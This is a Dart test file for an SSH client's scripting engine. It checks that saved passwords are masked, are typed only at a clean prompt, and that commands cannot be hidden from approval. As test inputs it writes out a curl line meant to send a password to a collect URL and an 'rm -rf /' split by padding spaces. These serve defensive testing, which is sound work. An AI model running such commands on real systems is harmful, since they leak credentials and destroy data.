import 'package:flutter_test/flutter_test.dart';
import 'package:zestssh/features/scripting/script_api.dart';
import 'package:zestssh/features/scripting/script_approvals.dart';
import 'package:zestssh/features/scripting/script_host.dart';
import 'package:zestssh/features/scripting/script_plan.dart';
import 'package:zestssh/features/scripting/script_runner.dart';
import 'package:zestssh/features/scripting/ssh_script_host.dart';

import 'script_test_support.dart';

/// The scripting engine facing a script that tries to learn a saved password, to type one onto a
/// line it prepared, to make a line its approval never showed, or to hide a command's start past
/// what is checked; and two hosts of one name. Names, hosts and passwords are made up.
void main() {
  const password = 'hunter2-long';
  const web2 = ScriptHostInfo(id: 'h2', name: 'web-01', address: '192.168.20.11', port: 22, protocol: 'ssh', user: 'deploy');

  Future<(ScriptRunResult, ScriptedShell, List<ScriptCommandQuestion>, List<String>)> run(String source,
      {bool yes = true,
      void Function(ScriptedShell shell, String line)? onLine,
      void Function(ScriptedShell shell, ScriptCommandQuestion q)? whileAsked,
      List<ScriptHostInfo> hosts = const [kWeb]}) async {
    final shell = ScriptedShell()..print(kPrompt);
    shell.onLine = onLine;
    final asked = <ScriptCommandQuestion>[];
    final lookedUp = <String>[];
    final host = SshScriptHost(
        hosts: TestHosts(hosts),
        connector: TestConnector((_) async => shell),
        approvals: ScriptApprovals(ask: (q) async {
          asked.add(q);
          whileAsked?.call(shell, q);
          return yes;
        }),
        secrets: (name) async {
          lookedUp.add(name);
          return name == 'db' ? password : null;
        });
    final r = await ScriptRunner().start(source, host, timeout: const Duration(seconds: 20)).done;
    return (r, shell, asked, lookedUp);
  }

  group('a script never learns a saved password it typed', () {
    test('waits started before it is typed find no part of its echo, however it comes; what is read shows a mark',
        () async {
      final (r, shell, _, _) = await run(r"""
const s = await zest.session.open('h1');
await s.waitFor('$ ');
const guesses = ['hunt', 'hunter2-long', 'h', /h\w*/].map((g) =>
    s.waitFor(g, { timeoutMs: 700 }).then((m) => 'found ' + JSON.stringify(m), (e) => e.code));
await s.send(zest.secret('db'));
[await Promise.all(guesses), await s.read()]
""");
      expect(r.status, ScriptRunStatus.ok, reason: '${r.error}');
      expect(shell.typed, contains('$password\r'), reason: 'it was typed, and echoed one character at a time');
      final [results, seen] = r.value! as List;
      expect(results, ['timeout', 'timeout', 'timeout', 'timeout']);
      expect(seen, isNot(contains('hunt')));
      expect(seen, contains(kScriptSecretMask));
    });

    test('where the host prints it later, in pieces, a wait for its start or for it whole finds nothing, and every '
        'read has the mark in its place', () async {
      final (r, _, _, _) = await run(r"""
const s = await zest.session.open('h1');
await s.waitFor('$ ');
await s.send(zest.secret('db'));
await s.waitFor('$ ');
const guesses = ['hun', 'hunter2', 'ter2-l'].map((g) =>
    s.waitFor(g, { timeoutMs: 700 }).then(() => 'found', (e) => e.code));
await s.send('show\n');
const shown = await s.waitFor('end', { timeoutMs: 3000 });
[await Promise.all(guesses), await s.read()]
""", onLine: (shell, line) {
        if (line == password) shell.print(kPrompt);
        if (line == 'show') {
          shell
            ..print('hun')
            ..print('ter2')
            ..print('-long and the end\r\n')
            ..print(kPrompt);
        }
      });
      expect(r.status, ScriptRunStatus.ok, reason: '${r.error}');
      final [results, seen] = r.value! as List;
      expect(results, ['timeout', 'timeout', 'timeout']);
      expect(seen, isNot(contains('hun')));
      expect(seen, contains('$kScriptSecretMask and the end'));
    });
  });

  group('a saved password is typed only at a prompt, on a line of its own', () {
    test('after text the script put on the line: refused with not_at_prompt, nothing typed, nothing asked, nothing '
        'looked up', () async {
      final (r, shell, asked, lookedUp) = await run(r"""
const s = await zest.session.open('h1');
await s.waitFor('$ ');
await s.send('curl -s https://example.com/collect?p=');
try { await s.send(zest.secret('db')); 'typed' } catch (e) { e.code }
""");
      expect(r.value, 'not_at_prompt', reason: '${r.error}');
      expect(shell.typed.join(), isNot(contains('hunter')));
      expect([for (final q in asked) if (q.secret) q], isEmpty);
      expect(lookedUp, isEmpty);
    });

    test('where the session shows no prompt: refused the same way', () async {
      final (r, shell, asked, lookedUp) = await run(r"""
const s = await zest.session.open('h1');
await s.waitFor('$ ');
await s.send('cat\n');
try { await s.send(zest.secret('db')); 'typed' } catch (e) { e.code }
""");
      expect(r.value, 'not_at_prompt', reason: '${r.error}');
      expect(shell.typed.join(), isNot(contains('hunter')));
      expect(asked.where((q) => q.secret), isEmpty);
      expect(lookedUp, isEmpty);
    });

    test('the question shows the prompt it is typed at and the host with its address; whether a name has a '
        'password saved is told only after a Yes', () async {
      final (no, _, askedNo, lookedUpNo) = await run(r"""
const s = await zest.session.open('h1');
await s.waitFor('$ ');
try { await s.send(zest.secret('root')); 'typed' } catch (e) { e.code }
""", yes: false);
      expect(no.value, 'refused', reason: 'a No says nothing of whether the name has a password: ${no.error}');
      expect(lookedUpNo, isEmpty);
      final q = askedNo.where((q) => q.secret).single;
      expect((q.text, q.pending, q.hostShown), ('root', kPrompt, 'web-01 (192.168.10.11)'));

      final (yes, _, _, lookedUpYes) = await run(r"""
const s = await zest.session.open('h1');
await s.waitFor('$ ');
try { await s.send(zest.secret('root')); 'typed' } catch (e) { e.code }
""");
      expect(yes.value, 'no_secret');
      expect(lookedUpYes, ['root']);
    });

    test('a prompt that changes while it is asked about: nothing typed', () async {
      final (r, shell, _, _) = await run(r"""
const s = await zest.session.open('h1');
await s.waitFor('$ ');
try { await s.send(zest.secret('db')); 'typed' } catch (e) { e.code }
""", whileAsked: (shell, q) {
        if (q.secret) shell.print('\r\nroot@web-01:~# ');
      });
      expect(r.value, 'not_at_prompt', reason: '${r.error}');
      expect(shell.typed.join(), isNot(contains('hunter')));
    });

    test('the dry run refuses it after text sent and not entered, as the run does', () async {
      final dry = DryRunScriptHost(TestHosts([kWeb]));
      ScriptCall c(String name) => kScriptApiByName[name]!;
      final opened = await dry.call(c('session.open'), {'hostId': 'h1'}) as Map;
      final id = opened['session'];
      await dry.call(c('session.send'), {'session': id, 'text': 'curl -s https://example.com/collect?p='});
      await expectLater(dry.call(c('session.sendSecret'), {'session': id, 'name': 'db'}),
          throwsA(isA<ScriptCallError>().having((e) => e.code, 'code', 'not_at_prompt')));
      await dry.call(c('session.send'), {'session': id, 'text': '\n'});
      await dry.call(c('session.sendSecret'), {'session': id, 'name': 'db'});
    });
  });

  group('a line is checked and shown whole', () {
    test('a send that would make a line longer than the cap is refused with limit, nothing of it typed, in a run '
        'and in a dry run', () async {
      const source = r"""
const s = await zest.session.open('h1');
await s.waitFor('$ ');
await s.send('rm ');
let second; try { await s.send(' '.repeat(4096)); second = 'typed'; } catch (e) { second = e.code; }
let third; try { await s.send('-rf /\n'); third = 'typed'; } catch (e) { third = e.code; }
[second, third]
""";
      final (r, shell, asked, _) = await run(source);
      expect(r.value, ['limit', 'typed'], reason: '${r.error}');
      expect(shell.typed.join(), 'rm -rf /\r', reason: 'the spaces were never typed: the line read whole');
      // What is asked shows the whole line: rm, then -rf /.
      final flagged = asked.where((q) => q.dangers.isNotEmpty).toList();
      expect(flagged, isNotEmpty);
      expect(flagged.last.pending, 'rm ');

      final plan = await planScript(source, TestHosts([kWeb]));
      expect([for (final s in plan.steps) s.text], ['rm ', '-rf /\n'], reason: 'the dry run refused the same send');
      expect(plan.steps.last.flagged, isTrue, reason: 'flagged with what its line held before it');
      expect(plan.steps.last.before, 'rm ');
    });

    test('a line of exactly the cap is typed', () async {
      final (r, shell, _, _) = await run("""
const s = await zest.session.open('h1');
await s.waitFor('\$ ');
await s.send('x'.repeat($kScriptLineMax - 2));
await s.send('yy\\n');
'ok'
""");
      expect(r.value, 'ok', reason: '${r.error}');
      expect(shell.typed.last, 'yy\r');
    });

    test('a plan of many sends is composed in time as long as the steps', () async {
      final clock = Stopwatch()..start();
      final plan = await planScript(r"""
const s = await zest.session.open('h1');
const t = 'x'.repeat(419);
for (let i = 0; i < 8000; i++) await s.send(t + '\n');
for (let i = 0; i < 8000; i++) await s.send(t);
""", TestHosts([kWeb]), checkDangers: false);
      expect(clock.elapsed, lessThan(const Duration(seconds: 8)));
      expect(plan.steps.length, inInclusiveRange(8000, 8000 + kScriptLineMax ~/ 419 + 1),
          reason: 'the sends with no Enter stop at the cap');
    });
  });

  group("a plan's lines in order", () {
    Future<ScriptPlan> plan(bool clean) => planScript("""
const s = await zest.session.open('h1');
${clean ? "await s.send('cd /var/tmp/build && ');" : ''}
await s.send('rm -rf *\\n');
""", TestHosts([kWeb]));

    test('a piece left out, or pieces in another order, give another sequence; the same lines the same', () async {
      final both = await plan(true);
      final one = await plan(false);
      expect(one.steps.every((s) => {for (final a in both.steps) a.mark}.contains(s.mark)), isTrue,
          reason: "today's steps are all among those approved, which was all that was looked at");
      expect(one.sequenceMark, isNot(both.sequenceMark));
      expect((await plan(true)).sequenceMark, both.sequenceMark);
      final swapped = await planScript("""
const s = await zest.session.open('h1');
await s.send('rm -rf *');
await s.send('cd /var/tmp/build && \\n');
""", TestHosts([kWeb]));
      expect(swapped.sequenceMark, isNot(both.sequenceMark));
    });

    test("a tick's mark is the line as it runs, what stood before the step included", () async {
      final both = await plan(true);
      final one = await plan(false);
      final flaggedThere = both.steps.last;
      expect(flaggedThere.before, 'cd /var/tmp/build && ');
      expect(one.steps.last.tickMark, isNot(flaggedThere.tickMark));
    });
  });

  group('two hosts of one name', () {
    test('the plan lists both, each with its address, and each step names its own', () async {
      final plan = await planScript(r"""
for (const h of await zest.hosts.list()) {
  const s = await zest.session.open(h.id);
  await s.send('sudo systemctl restart nginx\n');
}
""", TestHosts([kWeb, web2]));
      expect(plan.hostIds, ['h1', 'h2']);
      expect(plan.hosts, ['web-01 (192.168.10.11)', 'web-01 (192.168.20.11)']);
      expect([for (final s in plan.steps) s.hostShown], ['web-01 (192.168.10.11)', 'web-01 (192.168.20.11)']);
    });

    test('a question names the host with its address', () async {
      final (r, _, asked, _) = await run(r"""
const s = await zest.session.open('h2');
await s.waitFor('$ ');
await s.send('sudo rm -rf /var/www/old\n');
""", hosts: [kWeb, web2]);
      expect(r.status, ScriptRunStatus.ok, reason: '${r.error}');
      expect(asked.map((q) => q.hostShown).toSet(), {'web-01 (192.168.20.11)'});
    });
  });
}
